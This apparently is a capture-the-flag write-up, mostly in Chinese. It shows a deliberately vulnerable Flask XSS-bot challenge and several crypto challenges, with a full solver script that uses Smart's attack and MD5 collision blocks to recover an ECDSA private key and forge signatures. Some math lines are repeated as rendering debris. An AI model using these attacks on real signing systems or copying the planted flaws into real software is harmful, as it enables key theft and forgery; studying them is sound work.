@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        user = USERS_DB.get(username)
        if user and user.password == password:
            login_user(user)
            return redirect(url_for('index'))
        flash('Invalid credentials.')
    return render_template('login.html')

@app.route('/logout')
@login_required
def logout():
    logout_user()
    return redirect(url_for('index'))

@app.route('/profile', methods=['GET', 'POST'])
@login_required
def profile():
    if request.method == 'POST':
        current_user.bio = request.form['bio']
        print(current_user.bio)
        return redirect(url_for('index'))
    return render_template('profile.html')

@app.route('/ticket', methods=['GET', 'POST'])
def ticket():
    if request.method == 'POST':
        ticket = request.form['ticket']
        response = make_response(redirect(url_for('index')))
        response.set_cookie('ticket', ticket)
        return response
    return render_template('ticket.html')

@app.route("/view", methods=["GET"])
@login_required
def view_user():
    """
    # I found a bug in it.
    # Until I fix it, I've banned /api/bio/. Have fun :)
    """
    username = request.args.get("username",default=current_user.username)
    visit_url(f"http://localhost/api/bio/{username}")
    template = f"""
    {{% extends "base.html" %}}
    {{% block title %}}success{{% endblock %}}
    {{% block content %}}
    <h1>bot will visit your bio</h1>
    <p style="margin-top: 1.5rem;"><a href="{{{{ url_for('index') }}}}">Back to Home</a></p>
    {{% endblock %}}
    """
    return render_template_string(template)

@app.route("/api/bio/<string:username>", methods=["GET"])
@login_required
def get_user_bio(username):
    if not current_user.username == username:
        return "Unauthorized", 401
    user = USERS_DB.get(username)
    if not user:
        return "User not found.", 404
    return user.bio

def visit_url(url):
    try:
        flag_value = os.environ.get('FLAG', 'flag{fake}')

        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True, args=["--no-sandbox"])
            context = browser.new_context()

            context.add_cookies([{
                'name': 'flag',
                'value': flag_value,
                'domain': 'localhost',
                'path': '/',
                'httponly': True
            }])

            page = context.new_page()
            page.goto("http://localhost/login", timeout=5000)
            page.fill("input[name='username']", "admin")
            page.fill("input[name='password']", admin_password)
            page.click("input[name='submit']")
            page.wait_for_timeout(3000)
            page.goto(url, timeout=5000)
            page.wait_for_timeout(5000)
            browser.close()

    except Exception as e:
        print(f"Bot error: {str(e)}")

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=5000)
```

# Crypto

## sign in the ca7s(补)

> Sign in the cats, so that you can cat the flag! 🐱
> Note: This is the easy version of “sign the ca7s”.

```py
from Crypto.Util.number import bytes_to_long
from hashlib import md5
import os

FLAG = os.environ.get("FLAG", "flag{**redacted**}")

E = EllipticCurve(GF(0x1337_ca7_eae368ff5d702e6067aaaa77ca_ca7_1337), [0, 3])
G, n = E(1, 2), E.order()

def sign(priv, ctx, msg):
    k = bytes_to_long(ctx + md5(str(priv).encode() + msg).digest())
    z = bytes_to_long(md5(ctx + msg).digest())
    r = int((k * G).x()) % n
    s = (pow(k, -1, n) * (z + r * priv)) % n
    return r, s

def verify(pub, ctx, msg, sig):
    z = bytes_to_long(md5(ctx + msg).digest())
    r, s = sig
    if 0 < r < n and 0 < s < n:
        return r == int((pow(s, -1, n) * (z * G + r * pub)).x()) % n

def chall(level, flag):
    priv = randint(1, n - 1)
    pub = priv * G
    msg = os.urandom(64)

    print(f"=== level {level} ===")
    for _ in range(catalan_number(level)):
        ctx = bytes.fromhex(input('context: '))
        r, s = sign(priv, ctx, msg)
        assert verify(pub, ctx, msg, (r, s))
        if level <= 1: print('message:', msg.hex())
        if level <= 2: print('sign:', r)
        if level <= 3: print('ature:', s)

    r, s = map(int, input('signature: ').split())
    assert verify(pub, b'n1junior_2025', f'cat /flag{level}'.encode(), (r, s))
    print(f'flag{level}:', flag)

if __name__ == "__main__":
    chall(0, "💧")
    chall(1, "🐱")
    chall(2, FLAG)
```

ECDSA的一个变种ECDSA的一个变种ECDSA的一个变种

曲线y2=x3+3曲线y^{2}=x^{3}+3
曲线y2=x3+3

pub=priv⋅Gpub=priv\cdot Gpub=priv⋅G
z=bytes_to_long(md5(ctx+msg))z=bytes{\_}to{\_}long(md5(ctx+msg))z=bytes_to_long(md5(ctx+msg))

k正常来说，是1到n−1的随机数k正常来说，是1到n-1的随机数k正常来说，是1到n−1的随机数
但此处，k=bytes_to_long(ctx+md5(priv+msg))但此处，k=bytes{\_}to{\_}long(ctx+md5(priv+msg))但此处，k=bytes_to_long(ctx+md5(priv+msg))

ctx是我们可控的，其余与正常的ECDSA一致ctx是我们可控的，其余与正常的ECDSA一致ctx是我们可控的，其余与正常的ECDSA一致

r=(k∗G)_x(modn)r=(k*G)_{\_x}\pmod nr=(k∗G)_x​(modn)
s=k−1(z+r∗priv)(modn)s=k^{-1}(z+r*priv)\pmod ns=k−1(z+r∗priv)(modn)

sign:(r,s)sign: (r,s)sign:(r,s)

verify:r==(s−1(z∗G+r∗pub))_x(modn)verify: r==(s^{-1}(z*G+r*pub))_{\_x}\pmod nverify:r==(s−1(z∗G+r∗pub))_x​(modn)

level0和level1都是一次签名验证，得到msg、r、slevel0和level1都是一次签名验证，得到msg、r、slevel0和level1都是一次签名验证，得到msg、r、s
level2是两次签名验证，得到两对(r,s)level2是两次签名验证，得到两对(r,s)level2是两次签名验证，得到两对(r,s)

同时，还需要对指定消息进行签名伪造，通过验证同时，还需要对指定消息进行签名伪造，通过验证同时，还需要对指定消息进行签名伪造，通过验证
伪造签名，需要使用到私钥priv，而k是未知的伪造签名，需要使用到私钥priv，而k是未知的伪造签名，需要使用到私钥priv，而k是未知的
尝试构造格，但貌似失败了……尝试构造格，但貌似失败了……尝试构造格，但貌似失败了……

下面参考[大佬的wp](https://zhuanlan.zhihu.com/p/1950219134483796140)

这里我忽视了一个**最重要的点**，`n = E.order()`，我觉得没什么问题，但实际上，打印出来你会发现，**曲线的阶刚好为模数！！！**

因此，曲线上的所有的点可以构成一个循环群，所有的点都可以表示为某个生成元的倍数

r=(k∗G)_x(modn)r=(k*G)_{\_x}\pmod nr=(k∗G)_x​(modn)

`k`的求解，正是`ECDLP`(此处`r G n`均已知)，正常来说**ECDLP**的求解是很困难的，但因为曲线的**阶等于模数**，导致了可以通过**smart attack**来求解`k`，具体推导看[这个](https://www.cnblogs.com/futihuanhuan/p/18310044)，就不详细阐述，同时`k`是一个不大于**2^128**的数(在`level0 level1`中，本地调试好几次都被中断了，因为`y`有两个，对应`k`也会有两个)

在`level0 level1`中，我们都令**ctx=b’'**，方便我们准确判断**k的上界**

但是到了`level2`，我们无法获取到`msg`，只有两对`(r,s)`，无法像前面一条关系式直接推出私钥`priv`

s1∗k1=(z1+r1∗priv)(modn)s_{1}*k_{1}=(z_{1}+r_{1}*priv)\pmod ns1​∗k1​=(z1​+r1​∗priv)(modn)
s2∗k2=(z2+r2∗priv)(modn)s_{2}*k_{2}=(z_{2}+r_{2}*priv)\pmod ns2​∗k2​=(z2​+r2​∗priv)(modn)

同时注意题目使用的算法是`md5`！！！这是破局的关键

有这样的两个**字节串**S1 S2，满足：

- S1 != S2
- 对于任意**字节串** suf（可以为空），**MD5(S1+suf) == MD5(S2+suf)**

详情见[密码学家 Marc Stevens的研究](https://marc-stevens.nl/research/hashclash/)，[S1文本](https://marc-stevens.nl/research/hashclash/ChosenPrefixCollisions/collision1.txt)，[S2文本](https://marc-stevens.nl/research/hashclash/ChosenPrefixCollisions/collision2.txt)

这样得到`z1 = z2`

priv=(s1∗k1−s2∗k2)∗(r1−r2)−1(modn)priv=(s_{1}*k_{1}-s_{2}*k_{2})*(r_{1}-r_{2})^{-1}\pmod npriv=(s1​∗k1​−s2​∗k2​)∗(r1​−r2​)−1(modn)

然后，这里`k`的上下界都不好确定，本来以为k1≡k2(mod2128)k1\equiv k2\pmod {2^{128}}k1≡k2(mod2128)，但验证了一番，并不能确定正确的`k1 k2`，所以我直接不管了，反正`25%`的概率得到正确的`k1 k2`

```py
# sage
from pwn import *
from Crypto.Util.number import *
from hashlib import md5

io = process(['sage', 'server.sage'])

P = 0x1337_ca7_eae368ff5d702e6067aaaa77ca_ca7_1337
E = EllipticCurve(GF(P), [0, 3])
Fp = GF(P)
G = E(1, 2)
n = E.order()

S1 = '30820511A0030201020204010C0001300D06092A864886F70D0101040500303D311A3018060355040313114861736820436F6C6C6973696F6E204341311230100603550407130945696E64686F76656E310B3009060355040613024E4C301E170D3036303130313030303030315A170D3037313233313233353935395A3054311930170603550403131041726A656E204B2E204C656E7374726131163014060355040A130D436F6C6C6973696F6E61697273311230100603550407130945696E64686F76656E310B3009060355040613024E4C30820422300D06092A864886F70D01010105000382040F003082040A0282040100EE73E7D6B3B34FBAA1393D02A47425818DC84F86736E907228BBE8770203858D8CF1837AFF5E6C2213036AF3D95C77E9C2237D608CC4A9FB97308BBF9828612F1599E2615BCCDEDA5930532FB3DD117278E494401433630E7461C1DC9B801B2E552015A513FF7AE7973EF44B8352E4E04979B31EB600654D51F4A381CEBE3F0BD099D130D1456FABE04A3E9885C8C4FB297B86B57752CD6419809FE37E6286F07732D1E069A5B4E56670B8BBBAE5C211742A131D05711CF1FE32AF933F1EEF224762E3AADAC17C40E448CA41A879A03D3CF665F239C7F3FE82B384E835E7C9E8BDEE30C268A2121284789DF42F44906F19B79026464436E1DA65FA0C53A377FA0D2B012B7DDC2855DAE5B55151E28034112120B5E79EC5F26A9F69DA85D74EF6A97A0B1164EFA25FB1AE26BA451CCDA7A2E784339C447D560549A60BF0676294BF580C919EC457025D3C7860B98296C0AB9FE5B1D353882E26C1F721B41899D972B5A1D5050B684536448010AF8C7AFF7CE8EACCB9B1FBBDD129D4F5D499FB812924DF302CB3C450233862979396B3A46CD0FF7F1426711C459297B65D1CEF66C18751E094BF08F3B2981C5CCE52D963D5A4259A64557E4D1B9EFE2D9A516D1E6EC8BB37066825AEA63616602BD7D11625A06A90739B4D0A06EA872A3AF9EBA12629BED67940561BD9374A89D60F0D722C9FEB6833EC53F0B0FD76AA047B66C90FCEB1D2E22CC099B9A4B93E0000000F54A895176E4C295A405FAF54CEE82D043A45CE40B155BE34EBDE784785A25B7F894D424FA127B157A8A120F99FE53102C81FA90E0B9BDA1BA775DF75D9152A80257A1ED352DD49E57E068FF3F02CABD4AC97DBBC3FA0205A74302F65C7F49A419E08FD54BFAFC14D78ABAAB30DDB3FC848E3DF02C5A40EDA248C9FF47482850CFDFBDD9BC55547B7404F5803C1BB81632173127E1A93B24AFB6E7A80450865DB374676D576BA5296CCC6C13082D1AB36521F1A8AD945466B9EF06AF43A02D70B7FB8B7DC6D268C3DBA6898F6552FA3FBB33DCBFADA7B33FA75D93AFE262BD37AFF75995FD0E9774BA5A26A7C443FF34E461502A2CB777E982D00737514B88ED28D61F428E88387DF2BF02230AD17A9D44FF364850A07DB42A7826AC2EE3899CAC3EC274721D476D96658F53716676587F8FF14DB8DE6741AFA2206DBA3B11828BA87C6E1E88A022F1AA8DDD037EAB049B5C7D3053D0A63D7861DEA07B3D8B720DE068CF47E657BB44450B85D52F749D59572DF0C0E3433B47C9AA19A856F1DC3CDADBAFB143035C85A53AF5722038F765C0D621B66B69FFFFD091D4A661A453BF1DAED1A3A2341B37D7F623B158F6EC02B49A25364430FCB5861483E1E9543ED2EE7E54A4C108A6E641940980EE60D14AEE559AF30037E75B2309CE021FFE3109BF2053892AB0AE403516E2AB58067F70203010001A31A301830090603551D1304023000300B0603551D0F0404030205E0'
S2 = '30820511A0030201020204020C0001300D06092A864886F70D0101040500303D311A3018060355040313114861736820436F6C6C6973696F6E204341311230100603550407130945696E64686F76656E310B3009060355040613024E4C301E170D3036303130313030303030315A170D3037313233313233353935395A3054311530130603550403130C4D6172632053746576656E73311A3018060355040A1311436F6C6C6973696F6E20466163746F7279311230100603550407130945696E64686F76656E310B3009060355040613024E4C30820422300D06092A864886F70D01010105000382040F003082040A02820401001A09B4CB40C7267AAF017F9BA47425818DC84F86736E907228BBE8770203858D8CF1837AFF5E6C2213036AF3D95C77E9C2237D608CC4A9FB97307BBF9828612F1599E2615BCCDEDA5930532FB3DD117278E494401433630E7461C1DC9B801B2E552015A513FF7AE7973EF44B8352E4E04979B31EB600654D51F4A481CEBE3F0BD099D130D1456FABE04A3E9885C8C4FB297B86B57752CD6419809FE37E6286F07732D1E069A5B4E56670B8BBBAE5C211742A131D05711CF1FE22AF933F1EEF224762E3AADAC17C40E448CA41A879A03D3CF665F239C7F3FE82B384E835E7C9E8BDEE30C268A2121284789DF42F44906F19B79026464436E1DA64FA0C53A377FA0D2B012B7DDC2855DAE5B55151E28034112120B5E79EC5F26A9F69DA85D74EF6A97A0B1164EFA25FB1AE26BA451CCDA7A2E784339C447D562549A60BF0676294BF580C919EC457025D3C7860B98296C0AB9FE5B1D353882E26C1F721B41899D972B5A1D5050B684536448010AF8C7AFF7CE8EACCB9B1FBBDC929D4F5D499FB812924DF302CB3C450233862979396B3A46CD0FF7F1426711C459297B65D1CEF66C18751E094BF08F3B2981C5CCE52D963D5A4259A64557E4D1B9EFE0D9A516D1E6EC8BB37066825AEA63616602BD7D11625A06A90739B4D0A06EA872A3AF9EBA12629BED67940561BD9374A89D60F0D722C9FEB6833EC53F0B0FD76A2047B66C90FCEB1D2E22CC099B9A4B93E0000000F54A895176E4C295A405FAF54CEE82D043A45CE40B155BE34EBDE784785A25B7F894D424FA127B157A8A120F99FE53102C81FA90E0B9BDA1BA775DF75D9152A80257A1ED352DD49E57E068FF3F02CABD4AC97DBBC3FA0205A74302F65C7F49A419E08FD54BFAFC14D78ABAAB30DDB3FC848E3DF02C5A40EDA248C9FF47482850CFDFBDD9BC55547B7404F5803C1BB81632173127E1A93B24AFB6E7A80450865DB374676D576BA5296CCC6C13082D1AB36521F1A8AD945466B9EF06AF43A02D70B7FB8B7DC6D268C3DBA6898F6552FA3FBB33DCBFADA7B33FA75D93AFE262BD37AFF75995FD0E9774BA5A26A7C443FF34E461502A2CB777E982D00737514B88ED28D61F428E88387DF2BF02230AD17A9D44FF364850A07DB42A7826AC2EE3899CAC3EC274721D476D96658F53716676587F8FF14DB8DE6741AFA2206DBA3B11828BA87C6E1E88A022F1AA8DDD037EAB049B5C7D3053D0A63D7861DEA07B3D8B720DE068CF47E657BB44450B85D52F749D59572DF0C0E3433B47C9AA19A856F1DC3CDADBAFB143035C85A53AF5722038F765C0D621B66B69FFFFD091D4A661A453BF1DAED1A3A2341B37D7F623B158F6EC02B49A25364430FCB5861483E1E9543ED2EE7E54A4C108A6E641940980EE60D14AEE559AF30037E75B2309CE021FFE3109BF2053892AB0AE403516E2AB58067F70203010001A31A301830090603551D1304023000300B0603551D0F0404030205E0'
S1 = bytes.fromhex(S1)
S2 = bytes.fromhex(S2)

print(f"[*] 模  数 P: {P}")
print(f"[*] 曲线阶 n: {n}")

def get_k(r, choice):
    r_fp = Fp(r)
    y_fp = (r_fp^3 + 3).sqrt()

    Q1 = E(r_fp, y_fp)
    Q2 = E(r_fp, -y_fp)

    k1 = SmartAttack(G, Q1, n)
    k2 = SmartAttack(G, Q2, n)
    if choice == 0:
        k = k1 if k1*G == Q1 and k1 < 2^128 else k2
        return k
    if choice == 2:
        return k1

def SmartAttack(P, Q, p):
    E = P.curve()
    Eqp = EllipticCurve(
        Qp(p, 2), [ZZ(t) + randint(0, p)*p for t in E.a_invariants()])

    P_Qps = Eqp.lift_x(ZZ(P.xy()[0]), all=True)
    for P_Qp in P_Qps:
        if GF(p)(P_Qp.xy()[1]) == P.xy()[1]:
            break

    Q_Qps = Eqp.lift_x(ZZ(Q.xy()[0]), all=True)
    for Q_Qp in Q_Qps:
        if GF(p)(Q_Qp.xy()[1]) == Q.xy()[1]:
            break

    p_times_P = p*P_Qp
    p_times_Q = p*Q_Qp

    x_P, y_P = p_times_P.xy()
    x_Q, y_Q = p_times_Q.xy()

    phi_P = -(x_P/y_P)
    phi_Q = -(x_Q/y_Q)
    k = phi_Q/phi_P
    return ZZ(k)

def sign(priv, ctx, msg):
    k = bytes_to_long(ctx + md5(str(priv).encode() + msg).digest())
    z = bytes_to_long(md5(ctx + msg).digest())
    r = int((k * G).x()) % n
    s = (pow(k, -1, n) * (z + r * priv)) % n
    return r, s

def solve_level_0_1(level):
    print(f"[*] --- 正在解决 Level {level} ---")
    io.recvuntil(f"=== level {level} ===\n".encode())
    ctx = b''
    io.recvuntil(b'context: ')
    io.sendline(ctx.hex().encode())

    msg_hex = io.recvline().strip().split(b': ')[1].decode()
    r = int(io.recvline().strip().split(b': ')[1])
    s = int(io.recvline().strip().split(b': ')[1])
    msg = bytes.fromhex(msg_hex)
    print(f"  [+] 收到 msg: {msg}")
    print(f"  [+] 收到 r: {r}")
    print(f"  [+] 收到 s: {s}")

    k = get_k(r, 0)
    z = bytes_to_long(md5(ctx + msg).digest())
    priv = ((s * k) - z) * pow(r, -1, n) % n
    print(f"  [+] 成功恢复私钥: {priv}")

    ctx_final = b'n1junior_2025'
    msg_final = f'cat /flag{level}'.encode()
    r_final, s_final = sign(priv, ctx_final, msg_final)
    print(f"  [+] 伪造的签名: r = {r_final}, s = {s_final}")

    io.recvuntil(b'signature: ')
    io.sendline(f"{r_final} {s_final}".encode())
    flag = io.recvline().decode().strip()
    print(f"  [SUCCESS] {flag}")
    print("-" * 50)

def solve_level_2():
    level = 2
    print(f"[*] --- 正在解决 Level {level} ---")
    io.recvuntil(f"=== level {level} ===\n".encode())

    ctx1 = S1
    io.recvuntil(b'context: ')
    io.sendline(ctx1.hex().encode())
    r1 = int(io.recvline().strip().split(b': ')[1])
    s1 = int(io.recvline().strip().split(b': ')[1])
    print(f"  [+] 收到签名1: r = {r1}, s = {s1}")
    k1 = get_k(r1, 2)

    ctx2 = S2
    io.recvuntil(b'context: ')
    io.sendline(ctx2.hex().encode())
    r2 = int(io.recvline().strip().split(b': ')[1])
    s2 = int(io.recvline().strip().split(b': ')[1])
    print(f"  [+] 收到签名2: r = {r2}, s = {s2}")
    k2 = get_k(r2, 2)

    priv = (s1*k1 - s2*k2) * inverse(r1 - r2, n) % n
    print(f"  [+] 恢复的私钥: {priv}")

    ctx_final = b'n1junior_2025'
    msg_final = f'cat /flag{level}'.encode()
    r_final, s_final = sign(priv, ctx_final, msg_final)
    print(f"  [+] 伪造的签名: r = {r_final}, s = {s_final}")

    io.recvuntil(b'signature: ')
    io.sendline(f"{r_final} {s_final}".encode())
    flag = io.recvline().decode().strip()
    print(f"  [SUCCESS] {flag}")

if __name__ == '__main__':
    solve_level_0_1(0)
    solve_level_0_1(1)
    solve_level_2()
    io.close()
```

## sign the ca7s*

> Sign the cats, so that you can cat the flag! 🐱

```py
from Crypto.Util.number import bytes_to_long
from hashlib import md5
import os

FLAG = os.environ.get("FLAG", "flag{**redacted**}")

E = EllipticCurve(GF(0x1337_ca7_eae368ff5d702e6067aaaa77ca_ca7_1337), [0, 3])
G, n = E(1, 2), E.order()

def sign(priv, ctx, msg):
    k = bytes_to_long(ctx + md5(str(priv).encode() + msg).digest())
    z = bytes_to_long(md5(ctx + msg).digest())
    r = int((k * G).x()) % n
    s = (pow(k, -1, n) * (z + r * priv)) % n
    return r, s

def verify(pub, ctx, msg, sig):
    z = bytes_to_long(md5(ctx + msg).digest())
    r, s = sig
    if 0 < r < n and 0 < s < n:
        return r == int((pow(s, -1, n) * (z * G + r * pub)).x()) % n

def chall(level, flag):
    priv = randint(1, n - 1)
    pub = priv * G
    msg = os.urandom(64)

    print(f"=== level {level} ===")
    for _ in range(catalan_number(level)):
        ctx = bytes.fromhex(input('context: '))
        r, s = sign(priv, ctx, msg)
        assert verify(pub, ctx, msg, (r, s))
        if level <= 1: print('message:', msg.hex())
        if level <= 2: print('sign:', r)
        if level <= 3: print('ature:', s)

    r, s = map(int, input('signature: ').split())
    assert verify(pub, b'n1junior_2025', f'cat /flag{level}'.encode(), (r, s))
    print(f'flag{level}:', flag)

if __name__ == "__main__":
    chall(1, "💧")
    chall(2, "🐱")
    chall(3, FLAG)
```

这题**升级**了，在`level3`中，我们只能得到五次签名验证的`s`
后续也需要使用到`hashclash`了，抽时间再继续学一波吧……

## sign one m0re*

> Can you break the one-more unforgeability of this signature scheme? 🖊
>
> 1. Can you break the one-more **unforgeability** of this **provably secure partially blind signature** scheme?
> 2. eROSion

```py
from fastecdsa.curve import secp256k1
from fastecdsa.point import Point
from secrets import randbelow
from hashlib import sha512
import signal
import os

FLAG = os.environ.get("FLAG", "flag{**redacted**}")

MAX_SESSIONS = 192

p, q, G = secp256k1.p, secp256k1.q, secp256k1.G
info = int.from_bytes(b"[N1CTF Junior 2025]", "big")
z = Point(info, pow(info ** 3 + 7, (p + 1) // 4, p), secp256k1)

class Signer:
    def __init__(self):
        self.x = randbelow(q)
        self.y = self.x * G
        self.sessions = {sid: (0, ) for sid in range(MAX_SESSIONS)}

    def get_public_key(self):
        return self.y

    def commit(self, sid):
        assert sid in range(MAX_SESSIONS), "Invalid session"
        assert self.sessions[sid][0] == 0, "Invalid state"
        u, s, d = [randbelow(q) for _ in range(3)]
        a, b = u * G, s * G + d * z
        self.sessions[sid] = (1, u, s, d)
        return a, b

    def sign(self, sid, e):
        assert sid in range(MAX_SESSIONS), "Invalid session"
        assert self.sessions[sid][0] == 1, "Invalid state"
        assert 1 < e < q, "Invalid query"
        _, u, s, d = self.sessions[sid]
        c = (e - d) % q
        r = (u - c * self.x) % q
        self.sessions[sid] = (2, )
        return r, c, s, d

class Verifier:
    def __init__(self):
        self.messages = set()

    def oracle(self, α, β, z, msg):
        to_hash = "||".join(map(str, [α.x, α.y, β.x, β.y, z.x, z.y, msg]))
        return int.from_bytes(sha512(to_hash.encode()).digest(), "big") % q

    def verify(self, pub, sig, msg):
        assert all(1 < x < q for x in sig), "Invalid signature"
        ρ, ω, σ, δ = sig
        if (ω + δ) % q == self.oracle(ρ * G + ω * pub, σ * G + δ * z, z, msg):
            self.messages.add(msg)
            if len(self.messages) == MAX_SESSIONS + 1:
                return FLAG
            return "Good signature"
        return "Bad signature"

signal.alarm(300)
signer = Signer()
verifier = Verifier()

while True:
    cmd, *args = input("> ").split()
    if cmd == "get_key":
        y = signer.get_public_key()
        print(f"y = ({y.x}, {y.y})")
    elif cmd == "commit":
        sid = int(args[0])
        a, b = signer.commit(sid)
        print(f"a = ({a.x}, {a.y})")
        print(f"b = ({b.x}, {b.y})")
    elif cmd == "sign":
        sid, e = int(args[0]), int(args[1])
        r, c, s, d = signer.sign(sid, e)
        print(f"{r = }")
        print(f"{c = }")
        print(f"{s = }")
        print(f"{d = }")
    elif cmd == "verify":
        sig, msg = tuple(map(int, args[:4])), args[4]
        print(verifier.verify(signer.get_public_key(), sig, msg))
```

## SM1¼*

> SM4 is a secure block cipher. So is SM1¼. 🔒

```py
from Crypto.Util.Padding import pad
from Crypto.Util.strxor import strxor
import os

FLAG = os.environ.get("FLAG", "flag{**redacted**}")

S = (
    0xD6, 0x90, 0xE9, 0xFE, 0xCC, 0xE1, 0x3D, 0xB7, 0x16, 0xB6, 0x14, 0xC2, 0x28, 0xFB, 0x2C, 0x05,
    0x2B, 0x67, 0x9A, 0x76, 0x2A, 0xBE, 0x04, 0xC3, 0xAA, 0x44, 0x13, 0x26, 0x49, 0x86, 0x06, 0x99,
    0x9C, 0x42, 0x50, 0xF4, 0x91, 0xEF, 0x98, 0x7A, 0x33, 0x54, 0x0B, 0x43, 0xED, 0xCF, 0xAC, 0x62,
    0xE4, 0xB3, 0x1C, 0xA9, 0xC9, 0x08, 0xE8, 0x95, 0x80, 0xDF, 0x94, 0xFA, 0x75, 0x8F, 0x3F, 0xA6,
    0x47, 0x07, 0xA7, 0xFC, 0xF3, 0x73, 0x17, 0xBA, 0x83, 0x59, 0x3C, 0x19, 0xE6, 0x85, 0x4F, 0xA8,
    0x68, 0x6B, 0x81, 0xB2, 0x71, 0x64, 0xDA, 0x8B, 0xF8, 0xEB, 0x0F, 0x4B, 0x70, 0x56, 0x9D, 0x35,
    0x1E, 0x24, 0x0E, 0x5E, 0x63, 0x58, 0xD1, 0xA2, 0x25, 0x22, 0x7C, 0x3B, 0x01, 0x21, 0x78, 0x87,
    0xD4, 0x00, 0x46, 0x57, 0x9F, 0xD3, 0x27, 0x52, 0x4C, 0x36, 0x02, 0xE7, 0xA0, 0xC4, 0xC8, 0x9E,
    0xEA, 0xBF, 0x8A, 0xD2, 0x40, 0xC7, 0x38, 0xB5, 0xA3, 0xF7, 0xF2, 0xCE, 0xF9, 0x61, 0x15, 0xA1,
    0xE0, 0xAE, 0x5D, 0xA4, 0x9B, 0x34, 0x1A, 0x55, 0xAD, 0x93, 0x32, 0x30, 0xF5, 0x8C, 0xB1, 0xE3,
    0x1D, 0xF6, 0xE2, 0x2E, 0x82, 0x66, 0xCA, 0x60, 0xC0, 0x29, 0x23, 0xAB, 0x0D, 0x53, 0x4E, 0x6F,
    0xD5, 0xDB, 0x37, 0x45, 0xDE, 0xFD, 0x8E, 0x2F, 0x03, 0xFF, 0x6A, 0x72, 0x6D, 0x6C, 0x5B, 0x51,
    0x8D, 0x1B, 0xAF, 0x92, 0xBB, 0xDD, 0xBC, 0x7F, 0x11, 0xD9, 0x5C, 0x41, 0x1F, 0x10, 0x5A, 0xD8,
    0x0A, 0xC1, 0x31, 0x88, 0xA5, 0xCD, 0x7B, 0xBD, 0x2D, 0x74, 0xD0, 0x12, 0xB8, 0xE5, 0xB4, 0xB0,
    0x89, 0x69, 0x97, 0x4A, 0x0C, 0x96, 0x77, 0x7E, 0x65, 0xB9, 0xF1, 0x09, 0xC5, 0x6E, 0xC6, 0x84,
    0x18, 0xF0, 0x7D, 0xEC, 0x3A, 0xDC, 0x4D, 0x20, 0x79, 0xEE, 0x5F, 0x3E, 0xD7, 0xCB, 0x39, 0x48,
)

FK = (
    0xA3B1BAC6, 0x56AA3350, 0x677D9197, 0xB27022DC,
)

CK = (
    0x00070E15, 0x1C232A31, 0x383F464D, 0x545B6269,
    0x70777E85, 0x8C939AA1, 0xA8AFB6BD, 0xC4CBD2D9,
    0xE0E7EEF5, 0xFC030A11, 0x181F262D, 0x343B4249,
    0x50575E65, 0x6C737A81, 0x888F969D, 0xA4ABB2B9,
    0xC0C7CED5, 0xDCE3EAF1, 0xF8FF060D, 0x141B2229,
    0x30373E45, 0x4C535A61, 0x686F767D, 0x848B9299,
    0xA0A7AEB5, 0xBCC3CAD1, 0xD8DFE6ED, 0xF4FB0209,
    0x10171E25, 0x2C333A41, 0x484F565D, 0x646B7279,
)

l2b = lambda x: x.to_bytes(4, "big")
b2l = lambda x: int.from_bytes(x, "big")
τ   = lambda x: b2l(bytes(S[y] for y in l2b(x)))
rol = lambda x, y: ((x << y) | (x >> (32 - y))) & 0xFFFFFFFF
L   = lambda x: x ^ rol(x, 2) ^ rol(x, 10) ^ rol(x, 18) ^ rol(x, 24)
L_  = lambda x: x ^ rol(x, 13) ^ rol(x, 23)
T   = lambda x: L(τ(x))
T_  = lambda x: L_(τ(x))

def enc_block(key, block, nr=32):
    K = [b2l(key[i : i + 4]) ^ FK[i // 4] for i in range(0, 16, 4)]
    X = [b2l(block[i : i + 4]) for i in range(0, 16, 4)]
    for i in range(nr):
        K += [K[i] ^ T_(CK[i] ^ K[i + 1] ^ K[i + 2] ^ K[i + 3])]
        X += [X[i] ^ T(X[i + 1] ^ X[i + 2] ^ X[i + 3] ^ K[i + 4])]
    return b"".join(l2b(X[nr + 3 - i]) for i in range(4))

def enc(key, pt, nr=32):
    pt = pad(pt, 16)
    ct = bytes(16)
    for i in range(0, len(pt), 16):
        ct += enc_block(key, strxor(pt[i : i + 16], ct[-16 : ]), nr)
    return ct[16 : ]

key = os.urandom(16)
print(enc(key, FLAG.encode()).hex())
while True:
    pt = bytes.fromhex(input("> "))
    print(enc(key, pt, 10).hex())
```
